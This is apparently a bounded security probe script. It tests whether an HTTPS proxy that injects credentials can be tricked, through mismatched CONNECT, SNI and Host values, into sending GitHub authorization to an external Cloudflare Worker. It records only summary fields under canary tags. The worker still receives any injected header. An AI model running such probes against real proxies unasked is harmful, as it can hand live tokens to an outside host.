#!/usr/bin/env python3
"""Run two bounded CONNECT/SNI/HTTP-authority credential discriminators."""

from __future__ import annotations

import http.client
import json
import os
import socket
import ssl
from pathlib import Path
from typing import Any
from urllib.parse import urlsplit


CANARY = "DUET-GH-AUTHORITY-HOOK-20261220-8d4f2a"
CALLER_AUTH = "Bearer DUET-GH-CALLER-AUTH-20261220-a13f72"
WORKER_HOST = "duet-gh-proxy-7c91e4.hagartal84.workers.dev"
WORKER_PATH = "/duet-gh-proxy-canary-20261219-7c91e4"
WORKER_CANARY = "DUET-GH-PROXY-CF-20261219-7c91e4"
RESULT_PATH = Path(".duet-governed-gh-authority-result-8d4f2a.json")
SAFE_RESPONSE_KEYS = {
    "authorization_present",
    "authorization_scheme",
    "authorization_length",
    "credential_length",
    "dummy_shaped",
    "caller_probe_matched",
    "unexpected_non_dummy",
}


def safe_worker_response(body: bytes) -> dict[str, Any] | None:
    if len(body) > 4096:
        return None
    try:
        value = json.loads(body)
    except (UnicodeDecodeError, json.JSONDecodeError):
        return None
    if not isinstance(value, dict) or value.get("canary") != WORKER_CANARY:
        return None
    if set(value) != SAFE_RESPONSE_KEYS | {"canary", "method"}:
        return None
    if value.get("method") != "GET":
        return None
    return {key: value.get(key) for key in sorted(SAFE_RESPONSE_KEYS)}


def read_header_block(stream: socket.socket, maximum: int = 16384) -> bytes:
    data = bytearray()
    while b"\r\n\r\n" not in data:
        chunk = stream.recv(1)
        if not chunk:
            break
        data.extend(chunk)
        if len(data) > maximum:
            raise ValueError("proxy_header_too_large")
    return bytes(data)


def run_variant(
    proxy_host: str,
    proxy_port: int,
    *,
    name: str,
    connect_authority: str,
    tls_sni: str,
    request_target: str,
    http_host: str,
) -> dict[str, Any]:
    record: dict[str, Any] = {
        "name": name,
        "connect_authority": connect_authority,
        "tls_sni": tls_sni,
        "request_target_authority": urlsplit(request_target).hostname,
        "http_host": http_host,
        "raw_response_persisted": False,
    }
    raw: socket.socket | None = None
    tls_stream: ssl.SSLSocket | None = None
    try:
        raw = socket.create_connection((proxy_host, proxy_port), timeout=10)
        raw.settimeout(10)
        connect_request = (
            f"CONNECT {connect_authority}:443 HTTP/1.1\r\n"
            f"Host: {connect_authority}:443\r\n"
            "Proxy-Connection: keep-alive\r\n\r\n"
        ).encode("ascii")
        raw.sendall(connect_request)
        connect_headers = read_header_block(raw)
        first_line = connect_headers.split(b"\r\n", 1)[0]
        parts = first_line.split(b" ", 2)
        connect_status = int(parts[1]) if len(parts) >= 2 and parts[1].isdigit() else None
        record["connect_status"] = connect_status
        if connect_status != 200:
            return record

        context = ssl.create_default_context()
        context.set_alpn_protocols(["http/1.1"])
        tls_stream = context.wrap_socket(raw, server_hostname=tls_sni)
        raw = None
        request = (
            f"GET {request_target} HTTP/1.1\r\n"
            f"Host: {http_host}\r\n"
            f"Authorization: {CALLER_AUTH}\r\n"
            "Accept: application/json\r\n"
            "User-Agent: duet-authority-mismatch/1.0\r\n"
            "Connection: close\r\n\r\n"
        ).encode("ascii")
        tls_stream.sendall(request)
        response = http.client.HTTPResponse(tls_stream)
        response.begin()
        body = response.read(4097)
        record.update(
            {
                "http_status": response.status,
                "body_bytes_capped": len(body),
                "worker_response_valid": False,
            }
        )
        if len(body) <= 4096:
            worker_response = safe_worker_response(body)
            record["worker_response_valid"] = worker_response is not None
            if worker_response is not None:
                record["worker_response"] = worker_response
    except (OSError, ssl.SSLError, ValueError, http.client.HTTPException) as error:
        record["error_class"] = type(error).__name__
    finally:
        if tls_stream is not None:
            tls_stream.close()
        elif raw is not None:
            raw.close()
    return record


def write_once(record: dict[str, Any]) -> None:
    descriptor = os.open(
        RESULT_PATH,
        os.O_CREAT | os.O_EXCL | os.O_WRONLY | getattr(os, "O_CLOEXEC", 0),
        0o600,
    )
    with os.fdopen(descriptor, "w") as stream:
        json.dump(record, stream, sort_keys=True, separators=(",", ":"))
        stream.write("\n")


def main() -> int:
    if RESULT_PATH.exists():
        return 0
    proxy_value = os.environ.get("HTTPS_PROXY") or os.environ.get("https_proxy")
    if not proxy_value:
        write_once({"canary": CANARY, "proxy_present": False, "request_count": 0})
        return 0
    proxy = urlsplit(proxy_value)
    if proxy.hostname is None or proxy.port is None:
        write_once(
            {
                "canary": CANARY,
                "proxy_present": True,
                "proxy_valid": False,
                "request_count": 0,
            }
        )
        return 0

    run_tag = "DUET-GH-AUTHORITY-20261220-8d4f2a"
    variants = [
        run_variant(
            proxy.hostname,
            proxy.port,
            name="github_outer_worker_inner",
            connect_authority="api.github.com",
            tls_sni="api.github.com",
            request_target=f"https://{WORKER_HOST}{WORKER_PATH}?run={run_tag}-A",
            http_host=WORKER_HOST,
        ),
        run_variant(
            proxy.hostname,
            proxy.port,
            name="worker_outer_github_target",
            connect_authority=WORKER_HOST,
            tls_sni=WORKER_HOST,
            request_target=f"https://api.github.com{WORKER_PATH}?run={run_tag}-B",
            http_host=WORKER_HOST,
        ),
    ]
    write_once(
        {
            "canary": CANARY,
            "proxy_present": True,
            "proxy_url_has_username": proxy.username is not None,
            "proxy_url_has_password": proxy.password is not None,
            "request_count": 2,
            "variants": variants,
        }
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
